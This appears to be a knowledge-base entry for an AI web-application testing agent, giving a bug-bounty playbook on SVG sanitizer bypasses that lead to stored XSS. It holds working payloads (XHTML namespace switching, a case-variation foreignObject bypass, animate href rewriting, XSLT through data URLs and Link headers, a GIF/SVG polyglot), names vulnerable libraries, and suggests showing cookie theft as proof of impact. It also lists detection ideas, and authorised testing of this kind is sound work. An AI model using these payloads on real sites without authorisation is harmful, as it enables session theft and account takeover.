---
agent: webapp
version: 1
updated: '2026-11-04'
last_confirmed: '2026-11-04'
sources: 1
claims: 57
single_source_claims: 10
uncited_claims: 47
confidence: low
from_proposal: 20261104-140138.json
---

# SVG Sanitization Bypasses

When applications accept SVG file uploads and attempt to sanitize them, multiple bypass techniques can lead to stored XSS. These bypasses often exploit edge cases in how browsers parse SVG versus how sanitizers analyze it, or leverage features like XSLT processing and cross-format imports that sanitizers don't account for.

## When this applies

- Applications with SVG upload features (avatars, diagrams, documents, content creation tools)
- File upload endpoints that allow image/* MIME types without strict extension validation
- Platforms using popular SVG sanitization libraries (especially older versions)
- Preview or rendering features that display user-uploaded SVG content to other users

## Triage signals

- File upload accepts .svg extension or image/svg+xml MIME type
- Application uses JavaScript-based sanitization libraries visible in client-side code
- Preview or display feature renders SVG inline rather than as static image conversion
- Upload allows XML processing instructions or accepts namespaced elements
- Browser developer tools show third-party sanitization libraries like DOMPurify, sanitize-svg, or custom implementations

## Investigation path

### Test XML namespace switching for HTML element injection

1. Create SVG file with individual elements switched to XHTML namespace:
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg">
     <frame xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(document.domain)"></frame>
   </svg>
   ```
2. Upload and check if browsers render the namespaced element as HTML without requiring foreignObject wrapper [6af8be674919171a]
3. Test with iframe, frame, script, and other HTML tags
4. This bypasses sanitizers that only filter foreignObject elements but don't check namespace attributes

### Test case-sensitivity bypass on element filters

1. If sanitizer blocks `foreignObject`, test with case variations:
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg">
     <foreignobject>
       <iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(1)"></iframe>
     </foreignobject>
   </svg>
   ```
2. Browsers auto-correct `foreignobject` to camelCase `foreignObject` during rendering [6af8be674919171a]
3. JavaScript selectors like `querySelectorAll('foreignobject')` only match lowercase, missing the actual rendered element

### Test SVG animation for href manipulation

1. Upload SVG with animate element targeting link href:
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg">
     <a id="link" href="https://safe.com">
       <text>Click me</text>
       <animate href="#link" attributeName="href" to="javascript:alert(document.domain)" begin="0s" dur="0.1s" fill="freeze"/>
     </a>
   </svg>
   ```
2. Check if animate elements are allowed and can modify href to javascript: URLs [6af8be674919171a]
3. On Safari, test animateTransform as alternative technique for delayed href modification

### Test XSLT processing instruction with data URLs

1. Add xml-stylesheet processing instruction at file start:
   ```xml
   <?xml-stylesheet type="text/xsl" href="data:text/xsl;base64,[BASE64_ENCODED_XSLT]"?>
   <svg xmlns="http://www.w3.org/2000/svg"></svg>
   ```
2. XSLT payload should output HTML with script elements [6af8be674919171a]
3. Check document.domain in alert to verify execution is in document origin, not null origin
4. Note: Browsers may be deprecating data URL support in XSLT; test on current versions

### Test XSLT via HTTP Link header (Firefox-specific)

1. On endpoints where you control or can inject response headers, test:
   ```
   Link: <data:text/xsl,[URL_ENCODED_XSLT]>; rel="stylesheet"; type="text/xsl"
   ```
2. This works in Firefox even when response body is harmless XML [6af8be674919171a]
3. XSLT can use nested document() function to load second data URL with final payload
4. Response body doesn't need to be attacker-controlled; the header alone triggers execution

### Test cross-format import via use element (Safari)

1. Create GIF file containing SVG markup:
   ```xml
   GIF89a
   <svg id="x" xmlns="http://www.w3.org/2000/svg">
     <script>alert(document.domain)</script>
   </svg>
   ```
2. Upload as image file (bypass SVG filters)
3. Create SVG file referencing the GIF:
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg">
     <use href="payload.gif#x"/>
   </svg>
   ```
4. Safari imports PNG and GIF files as SVG via use element [6af8be674919171a]
5. GIF won't render directly as image but executes when imported via use

### Test strongest libraries for comparison

1. After finding bypasses, test against DOMPurify and darylldoyle/svg-sanitizer
2. These two were not bypassed in the research [6af8be674919171a]
3. If your payload bypasses these as well, it's likely a novel technique worth higher severity

## Common sanitizers and their weaknesses

- **mattkrick/sanitize-svg**: Vulnerable to namespace switching and case-sensitivity bypass [6af8be674919171a]
- **Borewit/svg-sanitizer**: Allows animate elements for href manipulation [6af8be674919171a]
- **Custom implementations**: Often miss XSLT processing instructions and namespace handling
- **DOMPurify & darylldoye/svg-sanitizer**: Currently resistant to known bypasses [6af8be674919171a]

## Proof of impact

- Demonstrate XSS executes in victim context when they view uploaded file
- Show session cookie theft or authenticated API calls from injected script
- For unauthenticated upload endpoints, show how an attacker can inject XSS that executes for privileged users (admins, support staff)
- Test on multiple browsers (Chrome, Firefox, Safari) as techniques are browser-specific

## Detection ideas

- Flag SVG uploads containing elements with xmlns attributes switching to XHTML namespace
- Detect xml-stylesheet processing instructions with data: URLs in uploaded files
- Monitor for use elements referencing non-.svg file extensions
- Alert on Link response headers with type="text/xsl" serving user-controlled content
- Block animate and animateTransform elements or restrict their allowed attributes
- Validate that foreignObject filtering is case-insensitive

## Pitfalls

- Not all techniques work in all browsers; test target browser base before reporting
- XSLT data URL support is being deprecated; verify current browser versions still support it
- Some programs consider XSS in self-uploaded files as self-XSS (not valid); confirm you can upload on behalf of victim or to shared galleries
- File type detection bypasses (GIF containing SVG) may be out of scope for some programs; check rules
- Content Security Policy may block some payloads; test with CSP-compliant techniques

## Related techniques

- HTML sanitization bypasses via mXSS and DOM clobbering
- XML External Entity (XXE) attacks in SVG parsers
- MIME type confusion and polyglot file attacks

## Sources

- 6af8be674919171a: https://portswigger.net/research/scalable-vector-grief